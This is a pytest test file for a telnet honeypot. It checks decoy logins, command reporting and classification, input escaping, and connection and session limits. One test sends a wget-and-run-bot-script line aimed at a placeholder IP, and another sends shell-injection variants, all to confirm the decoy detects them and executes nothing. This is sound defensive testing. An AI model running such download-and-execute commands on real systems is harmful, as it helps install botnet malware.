"""Telnet honeypot tests over raw sockets."""
import os
import socket
import time
from pathlib import Path

import pytest

from tests.firmware.conftest import TELNET_PORT, Conn
from tests.firmware.test_mqtt_host import classify

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
ECHO_OFF = bytes([IAC, WILL, 1])
ECHO_ON = bytes([IAC, WONT, 1])


def login(c, user, password):
    """Answer one login prompt; returns what the server sent meanwhile."""
    seen = c.read_until(b"login: ")
    c.send(user + "\r\n")
    seen += c.read_until(b"Password: ")
    c.send(password + "\r\n")
    return seen


def shell(hp):
    """Go through the two logins that lead to the decoy prompt."""
    c = Conn(TELNET_PORT)
    login(c, "root", "root")
    hp.next_event()
    login(c, "admin", "admin")
    hp.next_event()
    assert b"# " in c.read_until(b"# ")
    return c


def test_login_prompts_and_first_attempt_rejected(hp):
    c = Conn(TELNET_PORT)
    seen = login(c, "root", "12345")
    assert seen.startswith(b"\r\nlogin: ")
    assert ECHO_OFF in seen                               # password not echoed
    after = c.read_until(b"login: ")
    assert ECHO_ON in after and b"Login incorrect" in after

    ev = hp.next_event()
    assert (ev["protocol"], ev["service"]) == ("TELNET", "telnet")
    assert (ev["endpoint"], ev["method"]) == ("telnet/login", "LOGIN")
    assert ev["payload"] == "attempt=1&result=rejected&username=root&password=12345"
    assert ev["source_ip"] == "127.0.0.1"
    assert classify(ev) == ("credential_attempt", 60)
    c.close()


def test_second_attempt_opens_decoy_prompt_and_commands_are_reported(hp):
    c = Conn(TELNET_PORT)
    login(c, "root", "root")
    assert "result=rejected" in hp.next_event()["payload"]
    login(c, "admin", "admin")
    ev = hp.next_event()
    assert ev["payload"] == "attempt=2&result=accepted&username=admin&password=admin"
    banner = c.read_until(b"# ")
    assert b"Welcome" in banner

    c.send("uname -a\r\n")
    assert c.read_until(b"# ") == b"sh: uname: not found\r\n# "
    ev = hp.next_event()
    assert (ev["endpoint"], ev["method"]) == ("telnet/command", "COMMAND")
    assert ev["payload"] == "uname -a"
    assert classify(ev) == ("telnet_command", 50)

    c.send("cd /tmp; wget http://198.51.100.9/bot.sh; sh bot.sh\r\n")
    assert c.read_until(b"# ") == b"sh: cd: not found\r\n# "
    assert classify(hp.next_event()) == ("command_injection_attempt", 90)

    c.send("exit\r\n")
    assert hp.next_event()["payload"] == "exit"
    assert c.closed()


def test_nothing_typed_is_ever_executed(hp):
    marker = Path(f"/tmp/hg_pwned_{os.getpid()}")
    c = shell(hp)
    for line in (f"touch {marker}", f"sh -c 'touch {marker}'",
                 f"`touch {marker}`", f"$(touch {marker})",
                 f"; touch {marker}"):
        c.send(line + "\r\n")
        assert b": not found\r\n# " in c.read_until(b"# ")
        hp.next_event()
    c.close()
    time.sleep(0.3)
    assert not marker.exists()


def test_command_reply_escapes_control_bytes(hp):
    c = shell(hp)
    c.send(b"\x1b[2J\x07evil arg\r\n")
    reply = c.read_until(b"# ")
    assert reply == b"sh: \\x1b[2J\\x07evil: not found\r\n# "
    assert hp.next_event()["payload"] == "\\x1b[2J\\x07evil arg"
    c.close()


def test_telnet_negotiation_is_ignored(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send(bytes([IAC, DO, 3, IAC, WILL, 24, IAC, SB, 24, 0]) + b"xterm" +
           bytes([IAC, SE]) + b"ro" + bytes([IAC, DONT, 1]) + b"ot\r\n")
    c.read_until(b"Password: ")
    c.send(b"a" + bytes([IAC, IAC]) + b"b\r\n")           # escaped literal 0xFF
    ev = hp.next_event()
    assert ev["payload"] == "attempt=1&result=rejected&username=root&password=a\\xffb"
    c.close()


def test_line_endings_and_backspace(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send(b"rooX\x08t\r\x00")                            # CR NUL, backspace
    c.read_until(b"Password: ")
    c.send(b"pw\x7f\x7f\x7f\x7fok\n")                     # bare LF, over-delete
    ev = hp.next_event()
    assert ev["payload"].endswith("username=root&password=ok")
    c.close()


def test_blank_usernames_are_reprompted_then_dropped(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    for _ in range(6):
        c.send("\r\n")
        assert c.read_until(b"login: ").endswith(b"login: ")
    c.send("\r\n")
    assert c.closed()                                     # no event: nothing to report


def test_three_rejections_then_close_when_password_never_given(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send("admin\r\n")
    c.read_until(b"Password: ")
    c.close()
    ev = hp.next_event()
    assert ev["payload"] == "attempt=1&result=abandoned&username=admin"


def test_connection_without_login_reported_as_probe(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.close()
    ev = hp.next_event()
    assert (ev["endpoint"], ev["method"]) == ("telnet/connection", "TCP")
    assert ev["payload"] == "reason=no_login"
    assert classify(ev) == ("connection_probe", 10)


def test_idle_client_is_disconnected(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    t0 = time.time()
    assert c.closed(timeout=6)
    assert 1.5 < time.time() - t0 < 4
    assert hp.next_event()["payload"] == "reason=no_login"


def test_overlong_line_is_cut_and_reported(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send(b"A" * 300 + b"\r\n")
    ev = hp.next_event()
    assert (ev["endpoint"], ev["method"]) == ("telnet/violation", "MALFORMED")
    assert ev["payload"] == "reason=line_too_long&stage=username&data=" + "A" * 128
    assert c.closed()


def test_endless_line_without_newline_is_cut_off(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    try:
        c.send(b"B" * 5000)
    except OSError:
        pass
    ev = hp.next_event()
    assert ev["payload"].startswith("reason=line_too_long&stage=username")
    assert c.closed()


def test_overlong_password_does_not_leak_into_the_report(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send("root\r\n")
    c.read_until(b"Password: ")
    c.send(b"S" * 200 + b"\r\n")
    ev = hp.next_event()
    assert ev["payload"] == "reason=line_too_long&stage=password&data=root"
    assert c.eventually_closed()


def test_binary_garbage_is_escaped(hp):
    c = Conn(TELNET_PORT)
    c.read_until(b"login: ")
    c.send(b"\x00\x01\x02\xfe\"\\\r\n")
    c.read_until(b"Password: ")
    c.send("x\r\n")
    ev = hp.next_event()
    assert "username=\\x00\\x01\\x02\\xfe\"\\x5c&" in ev["payload"]
    ev["payload"].encode("ascii")
    c.close()


def test_command_limit_ends_the_session(hp):
    c = shell(hp)
    for i in range(8):
        c.send(f"cmd{i}\r\n")
        hp.next_event()
    assert c.eventually_closed()


def test_two_clients_at_once_third_is_refused(hp):
    a, b = Conn(TELNET_PORT), Conn(TELNET_PORT)
    a.read_until(b"login: ")
    b.read_until(b"login: ")
    third = Conn(TELNET_PORT)
    assert b"Too many connections" in third.read_until(b"connections\r\n")
    assert third.closed()

    # both admitted clients are served independently
    a.send("alice\r\n")
    b.send("bob\r\n")
    a.read_until(b"Password: ")
    b.read_until(b"Password: ")
    b.send("b\r\n")
    a.send("a\r\n")
    users = sorted(hp.next_event()["payload"].split("username=")[1][:5]
                   for _ in range(2))
    assert users == ["alice", "bob&p"]
    a.close()
    b.close()
    time.sleep(0.3)

    again = Conn(TELNET_PORT)                             # slots are released
    assert again.read_until(b"login: ").endswith(b"login: ")
    again.close()
    assert hp.next_event()["payload"] == "reason=no_login"


def test_session_time_limit(hp):
    """A client that keeps talking is still cut off at the session cap."""
    c = shell(hp)
    t0 = time.time()
    try:
        while time.time() - t0 < 12:
            c.send("\r\n")
            time.sleep(0.4)
            c.s.settimeout(0.05)
            try:
                if c.s.recv(64) == b"":
                    break
            except socket.timeout:
                pass
    except OSError:
        pass
    assert time.time() - t0 < 10
